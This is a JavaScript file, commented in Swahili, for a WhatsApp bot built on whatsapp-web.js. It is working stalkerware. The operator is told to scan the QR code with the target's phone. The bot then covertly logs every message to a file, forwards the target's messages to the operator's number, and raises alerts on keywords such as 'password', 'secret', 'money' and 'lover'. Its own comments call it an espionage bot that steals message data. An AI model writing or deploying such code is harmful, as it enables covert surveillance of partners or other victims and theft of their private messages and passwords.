
const { Client, LocalAuth } = require('whatsapp-web.js');
const qrcode = require('qrcode-terminal');
const fs = require('fs');

// ================= CONFIGURATION - INGIZA DATA ZAKO HAPA =================
const MY_NUMBER = '255XXXXXXXXX@c.us'; // WEKA NAMBA YAKO HAPA (mfano: 255712345678@c.us)
const TARGET_NUMBER = '255YYYYYYYY@c.us'; // WEKA NAMBA YA MLENGWA HAPA (mfano: 255788000000@c.us)
const KEYWORDS = ['pesa', 'siri', 'password', 'mpenzi', 'meeting', 'chezando']; // Maneno bot itayatafuta
// ==========================================================================

const client = new Client({
    authStrategy: new LocalAuth(),
    puppeteer: {
        handleArgs: true,
        args: ['--no-sandbox', '--disable-setuid-sandbox']
    }
});

// Kuzalisha QR Code
client.on('qr', (qr) => {
    console.log('=====================================================');
    console.log('SCAN QR CODE HII KWA SIMU YA MLENGWA AU YAKO:');
    qrcode.generate(qr, {small: true});
    console.log('=====================================================');
});

// Bot ikishajiunganisha
client.on('ready', () => {
    console.log('✅ Bot ya Ujasusi Iko Tayari! Inaanza kukusanya data...');
});

// Kazi ya kusoma na kuiba data ya messages
client.on('message', async msg => {
    const timestamp = new Date().toLocaleString();
    const sender = msg.from;
    const body = msg.body;

    // 1. Hifadhi kila message kwenye faili la spy_logs.txt (Database ya siri)
    const logEntry = `[${timestamp}] KUTOKA: ${sender} | UJUMBE: ${body}\n`;
    fs.appendFileSync('spy_logs.txt', logEntry);

    // 2. Kama message imetoka kwa mlengwa, itume kwako papo hapo
    if (sender === TARGET_NUMBER) {
        console.log(`🔍 Data imepatikana kutoka kwa mlengwa: ${body}`);
        client.sendMessage(MY_NUMBER, `🚨 *UPDATE YA UJASUSI*\n\nMlengwa amesema: ${body}`);
    }

    // 3. Kama message ina maneno muhimu (Keywords), ikujulishe
    if (KEYWORDS.some(word => body.toLowerCase().includes(word))) {
        console.log(`⚠️ Neno muhimu limeonekana: ${body}`);
        client.sendMessage(MY_NUMBER, `📌 *NENO MUHIMU LIMEONEKANA*\n\nUjumbe: ${body}\nKutoka: ${sender}`);
    }
});

// Anzisha Bot
client.initialize();
